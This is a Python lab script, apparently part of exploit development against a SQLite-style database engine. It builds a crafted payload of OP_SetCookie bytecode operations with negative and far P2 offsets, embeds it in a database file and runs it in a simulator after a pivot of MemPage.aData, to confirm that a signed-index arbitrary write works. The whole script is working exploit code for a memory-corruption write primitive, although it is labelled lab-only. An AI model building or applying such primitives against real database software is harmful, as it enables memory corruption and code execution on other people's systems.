#!/usr/bin/env python3
"""exp_far_p2.py - lab check: after ONE low32 pivot of MemPage.aData, does a *negative*
or *far* OP_SetCookie P2 land at canary + 4*P2 (i.e. signed 32-bit index) instead of
only canary+0..+small?

Program (21-opcode payload slot layout of agents/fce5-aop/mkprog.py / gen_pw.py):
  op0 SetCookie P1=2 P2=301          -> aData' = X-36
  op1 SetCookie P1=2 P2=-0x400       -> expect X-0x1000
  op2 SetCookie P1=2 P2=0            -> X
  op3 SetCookie P1=2 P2=+0x100       -> expect X+0x400
  op4 SetCookie P1=2 P2=+0x400       -> expect X+0x1000
  op5 Halt
sim_step2 = agents/arb-write/sim_arb.c + dump of c[-0x400], c[-0x100], c[0x100], c[0x400].

Lab only (Linux x86_64, XZone sim, -no-pie).  Work dir: WORK (/tmp/jop-step2/aw).
"""
import os
import subprocess
import sys

REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", ".."))
sys.path.insert(0, os.path.join(REPO, "agents", "arb-write"))
import gen_pw  # noqa: E402
import mkprog  # noqa: E402

WORK = os.environ.get("WORK", "/tmp/jop-step2/aw")
SIM = os.path.join(WORK, "sim_step2")
CANARY_LOW = 0x40000000


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, "big"), "little")


def main():
    ops = [
        mkprog.op("SetCookie", p1=2, p2=301, p3=bswap32(CANARY_LOW - 36)),
        mkprog.op("SetCookie", p1=2, p2=-0x400, p3=bswap32(0xAABBCCDD)),
        mkprog.op("SetCookie", p1=2, p2=0, p3=bswap32(0x11223344)),
        mkprog.op("SetCookie", p1=2, p2=0x100, p3=bswap32(0x13572468)),
        mkprog.op("SetCookie", p1=2, p2=0x400, p3=bswap32(0x55667788)),
        mkprog.op("Halt"),
    ]
    pay = mkprog.make_payload(ops)
    print("framing:", mkprog.check_framing(pay)[:2])
    db = os.path.join(WORK, "pfar.db")
    outdb = os.path.join(WORK, "opfar.db")
    gen_pw.build(db, pay, 42, 1016, None)
    env = dict(os.environ, XZ_PIVOT_LOW="%x" % CANARY_LOW, NB_SETCOOKIE="1")
    p = subprocess.run([SIM, "run", db, outdb], capture_output=True, text=True, env=env, timeout=60)
    err = p.stderr
    for l in (p.stdout + err).splitlines():
        if any(k in l for k in ("VACUUM main INTO", "XZ_PIVOT_VALUE", "NB_FAR_DUMP", "NBSEGV", "NBSETCOOKIE iDb=2 idx=")):
            print(l[:220])
    want = "base-0x1000(P2=-0x400)=aabbccdd"
    print("RESULT:", "SIGNED-INDEX OK" if want in err and "13572468" in err and "55667788" in err else "CHECK ABOVE")
    return 0


if __name__ == "__main__":
    sys.exit(main())
